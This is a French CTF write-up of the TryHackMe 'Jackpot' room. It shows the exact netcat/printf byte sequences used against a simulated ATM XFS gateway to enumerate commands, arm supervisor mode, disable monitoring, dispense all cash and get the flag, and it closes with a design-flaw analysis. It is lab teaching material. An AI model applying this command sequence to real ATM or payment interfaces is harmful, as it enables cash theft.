# TryHackMe — Jackpot : Write-up

[Room](https://tryhackme.com/room/jackpot)

## 1. Objectif

Le challenge *Jackpot* consiste à exploiter une passerelle XFS simulant le fonctionnement d’un distributeur automatique de billets. L’objectif est de récupérer le flag en interagissant directement avec le service, sans carte bancaire ni code PIN.


## 2. Découverte du service

Le premier objectif est d’identifier (nmap) les services exposés et de repérer la passerelle XFS accessible sur le port TCP `9100`.

La bannière du service indique le format des messages :

- 1 octet pour le type de message ;
- 4 octets pour l’identifiant de commande, en big-endian ;
- 2 octets pour la longueur du payload ;
- les octets du payload.

Les réponses sont précédées d’un champ de longueur sur 2 octets, puis contiennent des données JSON.

Deux types de messages sont disponibles :

- `0x01` : `GETINFO`, pour obtenir des informations ;
- `0x02` : `EXECUTE`, pour exécuter une commande.

## 3. Énumération des commandes XFS

La passerelle fournit une commande permettant d’obtenir les capacités du périphérique : `0x0304`.

La requête peut être construite directement dans le terminal avec `printf`, puis envoyée au service avec `nc` :

```
printf '\x01\x00\x00\x03\x04\x00\x00' | nc $HOST 9100 | strings
```

Décomposition de la requête :

- `\x01` : type `GETINFO` ;
- `\x00\x00\x03\x04` : commande `0x0304` ;
- `\x00\x00` : longueur du payload, égale à zéro.

La réponse révèle notamment les commandes suivantes :

| Commande                     | Identifiant | Fonction                        |
| ---------------------------- | ----------- | ------------------------------- |
| `WFS_INF_CDM_STATUS`         | `0x0301`    | État du distributeur            |
| `WFS_INF_CDM_CASH_UNIT_INFO` | `0x0303`    | Informations sur les cassettes  |
| `WFS_INF_CDM_CAPABILITIES`   | `0x0304`    | Capacités du périphérique       |
| `WFS_CMD_CDM_DISPENSE`       | `0x0401`    | Distribution des billets        |
| `WFS_CMD_CDM_ARM`            | `0x04F0`    | Activation du mode superviseur  |
| `WFS_CMD_CDM_SET_MONITOR`    | `0x04F1`    | Modification de la surveillance |
| `WFS_CMD_CDM_GET_FLAG`       | `0x04FF`    | Récupération du flag            |

Cette étape est déterminante : les identifiants des commandes sont obtenus en interrogeant le service, plutôt qu’en les devinant.

## 4. Calcul du code d’activation

Le challenge fournit un exécutable nommé `jackpot`. Il accepte un nonce en argument et calcule un code d’activation.

Le type du binaire peut être vérifié avec :

```
file ./jackpot
```

Les chaînes de caractères intégrées peuvent être examinées avec :

```
strings -a ./jackpot
```

L’exécution du programme avec le nonce fourni par le serveur permet d’obtenir le code :

```
./jackpot 574407
```

Résultat :

```
[*] session nonce : 574407
[*] activation code: 55336662
```

Le nonce est une valeur associée à la session. Le programme calcule le code correspondant, qui sera utilisé pour activer le mode superviseur.

## 5. Activation du mode superviseur

La commande `0x04F0` permet d’activer le mode superviseur. Le code doit être envoyé sous forme de texte ASCII sur huit octets.

La requête est construite et envoyée ainsi :

```
printf '\x02\x00\x00\x04\xf0\x00\x08%s' "$code" | nc -q 2 $HOST 9100 | strings
```

Avec le code calculé précédemment, la variable peut être définie ainsi :

```
code=55336662
```

La réponse attendue confirme l’activation du mode superviseur.

Une première difficulté venait du format du code : il ne fallait pas transmettre un entier binaire de quatre octets, mais les huit caractères ASCII du code.

## 6. Désactivation du moniteur

Une fois le mode superviseur activé, la commande `0x04F1` permet de désactiver la surveillance.

La requête est :

```
printf '\x02\x00\x00\x04\xf1\x00\x01%s' "0" | nc -q 2 $HOST 9100 | strings
```

Le payload contient un seul caractère ASCII, `0`, soit l’octet `0x30`. Il ne s’agit pas d’un octet nul.

La réponse confirme que la surveillance est désactivée.

## 7. Distribution des billets

La commande de distribution est `0x0401`. Dans ce challenge, elle fonctionne avec un message de type `GETINFO` et un payload vide :

```
printf '\x01\x00\x00\x04\x01\x00\x00' | nc -q 2 $HOST 9100 | strings
```

La réponse indique le nombre de billets distribués, leur valeur et le stock restant.

Chaque requête distribue 40 billets. Le stock initial étant de 280 billets, sept requêtes réussies sont nécessaires pour le vider.

La commande peut être répétée jusqu’à obtenir une réponse indiquant :

```
"remaining_notes": 0
```

La dernière réponse confirme que le coffre est vide et que la récupération du flag est disponible.

## 8. Récupération du flag

Une fois le stock épuisé, la commande `0x04FF` permet de récupérer le flag :

```
printf '\x01\x00\x00\x04\xff\x00\x00' | nc -q 2 $HOST 9100 | strings
```

Le flag est obtenu 



## 9. Analyse de sécurité

Ce challenge met en évidence plusieurs faiblesses de conception :

- **Exposition d’une interface de commande :** une passerelle réseau permet d’accéder à des fonctions sensibles du distributeur.
- **Mécanisme d’activation reproductible :** le code peut être calculé à partir d’un nonce accessible et d’un programme fourni.
- **Contrôle d’accès insuffisant :** l’activation du mode superviseur ne repose pas sur une authentification forte indépendante.
- **Surveillance désactivable :** une commande accessible permet de désactiver le moniteur.
- **Absence de validation métier suffisante :** la distribution répétée de billets est possible sans carte, code PIN ni transaction légitime.

Dans un environnement réel, ces interfaces devraient être isolées du réseau non fiable, les commandes sensibles devraient nécessiter une autorisation robuste, et les opérations financières devraient être liées à une transaction authentifiée et vérifiée côté serveur.

## 10. Conclusion

La résolution du challenge repose sur l’identification du protocole XFS, l’énumération des commandes disponibles, l’utilisation du binaire `jackpot` pour calculer le code d’activation, puis l’enchaînement des commandes de supervision, de désactivation du moniteur et de distribution.

La principale difficulté rencontrée était le format du code d’activation : la valeur devait être transmise en ASCII plutôt qu’en entier binaire. La table des capacités fournie par la passerelle a ensuite permis d’identifier les commandes nécessaires et de terminer le challenge.

